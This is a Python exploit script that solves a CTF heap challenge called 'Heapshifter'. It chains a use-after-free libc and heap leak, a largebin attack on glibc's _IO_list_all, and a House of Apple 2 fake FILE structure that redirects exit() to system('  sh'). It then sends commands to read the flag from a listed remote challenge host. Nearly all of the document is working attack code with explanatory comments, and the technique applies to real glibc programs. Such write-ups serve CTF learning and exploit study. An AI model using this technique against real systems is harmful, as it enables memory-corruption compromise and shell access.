#!/usr/bin/env python3
"""
Heapshifter solver — themCTF 2026
House of Apple 2 via largebin attack on _IO_list_all

Binary: PIE, Full RELRO, NX, Canary; 16 slots (0-15); size [0x410, 0x4d0]
UAF: free doesn't null ptr/size → UAF read/write
Edit: XOR with 8-byte key, writes exactly stored_size bytes
Alloc: rejects if slot already occupied (ptr != NULL)
16 slots total — budget carefully.

Strategy:
  Slot 0: A (0x418 alloc → 0x420 chunk) — libc leak via unsorted
  Slot 1: guard
  Slot 2: P1 (0x420 alloc → 0x430 chunk) — largebin (larger)
  Slot 3: guard
  Slot 4: Dprev (0x418 alloc → 0x420 chunk) — overflow prev_size into P2
  Slot 5: P2 (0x410 alloc → 0x420 chunk) — victim / fake FILE
  Slot 6: guard after P2
  Slot 7: reclaim unsorted to sort P1 (alloc different size from P1)
  Slot 8: trigger sort of P2 into largebin

Key insight: malloc(0x418) → chunk 0x420. Edit writes 0x418 bytes starting
at userdata. Userdata is 0x410 bytes usable + 8 bytes into next chunk's
prev_size field. This lets us control P2's prev_size = FILE._flags.
"""
from drv import *
import sys

mode = sys.argv[1] if len(sys.argv) > 1 else 'local'
context.log_level = 'info'

UNSORTED = 0x21ace0
IO_LIST_ALL = 0x21b680
WFILE_JUMPS = 0x2170c0
SYSTEM = 0x50d70
BINSH = 0x1d8678

if mode == 'remote':
    io = remote('13.238.150.105', 36970)
else:
    io = process([EXE])

hs = HS(io); hs.menu()

# ============================================================
# Phase 1: Libc leak via unsorted bin UAF
# ============================================================
hs.alloc(0, 0x418)    # A chunk 0x420 — will be used for leak only
hs.alloc(1, 0x410)    # guard (prevents top merge)
hs.free(0)             # A → unsorted; slot 0 still has stale ptr (UAF)
libc_leak = u64(hs.peek(0, 8))
libc = libc_leak - UNSORTED
log.success(f"libc = {hex(libc)}")
assert libc & 0xfff == 0

io_list_all = libc + IO_LIST_ALL
wfile_jumps = libc + WFILE_JUMPS
system_addr = libc + SYSTEM

# ============================================================
# Phase 2: Heap leak + largebin setup
# ============================================================
# We need contiguous: P1 (0x430) | guard (0x420) | Dprev (0x420) | P2 (0x420) | guard2 (0x420)
# But first, A is in unsorted. We need to consume it so our new allocs are contiguous.
# Alloc slot 2 with size 0x418 → reclaims A's 0x420 chunk (exact fit).
# Can't reuse slot 0 (occupied). Use fresh slot.
hs.alloc(2, 0x418)    # reclaims A from unsorted

# Now build the attack chain
hs.alloc(3, 0x420)     # P1: chunk 0x430 (larger in largebin)
hs.alloc(4, 0x410)     # guard between P1 and Dprev
hs.alloc(5, 0x418)     # Dprev: chunk 0x420 (edit 0x418 bytes → overflow 8 into P2 prev_size)
hs.alloc(6, 0x410)     # P2: chunk 0x420 (victim, smaller in largebin)
hs.alloc(7, 0x410)     # guard after P2

# Free P1 → unsorted
hs.free(3)

# Sort P1 to largebin: alloc a size that doesn't match P1 (0x430).
# Request 0x418 (wants 0x420 chunk) — P1 is 0x430, won't match; sorted to largebin.
# But wait, we need a free slot. Slot 8.
# Actually unsorted-to-largebin: request a LARGER size so glibc scans & sorts unsorted.
hs.alloc(8, 0x4d0)     # much larger → P1 sorted to largebin, new chunk from top
log.info("P1 sorted to largebin")

# Heap leak from P1 UAF (slot 3 still has stale ptr)
dlb = hs.peek(3, 32)
p1_fd  = u64(dlb[0:8]);  p1_bk  = u64(dlb[8:16])
p1_fdn = u64(dlb[16:24]); p1_bkn = u64(dlb[24:32])
log.info(f"P1 largebin: fd={hex(p1_fd)} bk={hex(p1_bk)} fdn={hex(p1_fdn)} bkn={hex(p1_bkn)}")

# P1 is alone in its bin → fd_nextsize = bk_nextsize = &P1
p1_addr = p1_fdn
log.success(f"P1 chunk = {hex(p1_addr)}")

# P2 address: P1 + 0x430(P1) + 0x420(guard) + 0x420(Dprev)
p2_addr = p1_addr + 0x430 + 0x420 + 0x420
log.success(f"P2 chunk = {hex(p2_addr)}")

# ============================================================
# Phase 3: Largebin attack — corrupt P1->bk_nextsize
# ============================================================
target = io_list_all - 0x20
log.info(f"target = _IO_list_all - 0x20 = {hex(target)}")

# Write to P1 via UAF (slot 3, size 0x420)
# Preserve fd/bk/fd_nextsize, corrupt bk_nextsize
payload_p1 = p64(p1_fd) + p64(p1_bk) + p64(p1_fdn) + p64(target)
hs.edit_want(3, payload_p1, 0x420)

# ============================================================
# Phase 4: Overflow Dprev → P2 prev_size
# ============================================================
# Dprev (slot 5, alloc 0x418, chunk 0x420):
# edit writes 0x418 bytes at userdata.
# userdata is [chunk+0x10 .. chunk+0x10+0x410-1] = 0x410 "safe" bytes
# then bytes [0x410..0x417] land at next_chunk's prev_size field (P2+0x0..P2+0x7)
# P2's prev_size == FILE._flags when _IO_list_all points to P2 chunk header.
#
# system("  sh") works — "  sh" is just "sh" with leading spaces.
dprev_want = b'\x00' * 0x410 + b'  sh\x00\x00\x00\x00'
hs.edit_want(5, dprev_want, 0x418)
log.info("Dprev overflow → P2 prev_size = '  sh'")

# ============================================================
# Phase 5: Trigger largebin sort — P2 enters bin, attack fires
# ============================================================
# Free P2 → unsorted
hs.free(6)
# Alloc size that won't match P2's 0x420 → forces sort → attack
hs.alloc(9, 0x4d0)
log.success("Largebin attack fired → *(_IO_list_all) = P2")

# ============================================================
# Phase 6: Build fake FILE at P2 (House of Apple 2)
# ============================================================
# _IO_list_all now points to P2 chunk header.
# FILE* = P2 chunk addr.
# FILE._flags  = prev_size = "  sh\0\0\0\0" (controlled!)
# FILE._IO_read_ptr = chunk_size field = 0x421 or similar
# FILE+0x10 onwards = userdata (our edit target)
#
# House of Apple 2 chain:
#   exit() → _IO_flush_all_lockp → iterates _IO_list_all
#   For our fake FILE:
#     1. Check: _IO_write_ptr > _IO_write_base (FILE+0x28 > FILE+0x20) → flush needed
#     2. vtable (FILE+0xd8) = _IO_wfile_jumps → calls _IO_wfile_overflow
#     3. _IO_wfile_overflow checks _wide_data (FILE+0xa0)
#     4. _wide_data->_IO_write_ptr > _wide_data->_IO_write_base → calls _IO_wdoallocbuf
#     5. _IO_wdoallocbuf checks _wide_data->_IO_buf_base == NULL → calls __doallocate
#     6. __doallocate = _wide_data->_wide_vtable[0x68] → system(fp)
#     7. fp = FILE* = P2 chunk = starts with "  sh\0..." → system("  sh") → shell!

ud = p2_addr + 0x10
wide_data_off = 0x100     # within userdata
wide_vtable_off = 0x1c0   # within userdata
wide_data_addr = ud + wide_data_off
wide_vtable_addr = ud + wide_vtable_off
lock_addr = ud + 0x200    # point _lock at zeroed region

buf = bytearray(0x410)

def put8(file_off, val):
    o = file_off - 0x10
    buf[o:o+8] = p64(val)

def put4(file_off, val):
    o = file_off - 0x10
    buf[o:o+4] = p32(val)

# FILE fields (offsets relative to FILE* = chunk header)
put8(0x20, 0)                    # _IO_write_base = 0
put8(0x28, 1)                    # _IO_write_ptr  = 1  (> base → triggers flush)
put8(0x88, lock_addr)            # _lock → writable zeros (lock acquire succeeds)
put8(0xa0, wide_data_addr)       # _wide_data → our fake wide_data
put4(0xc0, 0)                    # _mode = 0 (need _mode <= 0 for the wfile path? Actually need _mode > 0 for wide. Let me check.)
# Actually: _IO_flush_all_lockp checks: if (_mode <= 0 && _IO_write_ptr > _IO_write_base) → call overflow
# But the vtable is _IO_wfile_jumps whose overflow is _IO_wfile_overflow.
# _IO_wfile_overflow is called regardless of _mode when dispatched via vtable.
# For _IO_flush_all_lockp to call overflow, we need EITHER:
#   (_mode <= 0 && _IO_write_ptr > _IO_write_base)   → YES (mode=0, wptr=1>wbase=0)
# OR
#   (_mode > 0 && _wide_data->_IO_write_ptr > _wide_data->_IO_write_base)
# Let's use mode <= 0 path since it's simpler.
put4(0xc0, 0)                    # _mode = 0
put8(0xd8, wfile_jumps)          # vtable = _IO_wfile_jumps

# Fake _IO_wide_data at userdata+0x100
wd = wide_data_off
buf[wd+0x18:wd+0x20] = p64(0)   # wide _IO_write_base = 0
buf[wd+0x20:wd+0x28] = p64(1)   # wide _IO_write_ptr = 1 (> base)
buf[wd+0x30:wd+0x38] = p64(0)   # wide _IO_buf_base = 0 → triggers doallocate
buf[wd+0xe0:wd+0xe8] = p64(wide_vtable_addr)  # _wide_vtable → our fake vtable

# Fake wide vtable at userdata+0x1c0
wv = wide_vtable_off
buf[wv+0x68:wv+0x70] = p64(system_addr)  # __doallocate → system

hs.edit_want(6, bytes(buf), 0x410)
log.success("Fake FILE written to P2")

# ============================================================
# Phase 7: Trigger
# ============================================================
log.info("Calling exit() → _IO_flush_all → system('  sh')")
hs.leave()

try:
    io.sendline(b'echo PWNED; id; cat /home/ctf/flag.txt 2>/dev/null; cat flag.txt 2>/dev/null')
    res = io.recvrepeat(2)
    print(res.decode('latin1'))
    if b'PWNED' in res:
        log.success("GOT SHELL")
        io.interactive()
    else:
        log.failure("no shell")
except EOFError:
    log.failure("EOF — no shell")
    io.close()
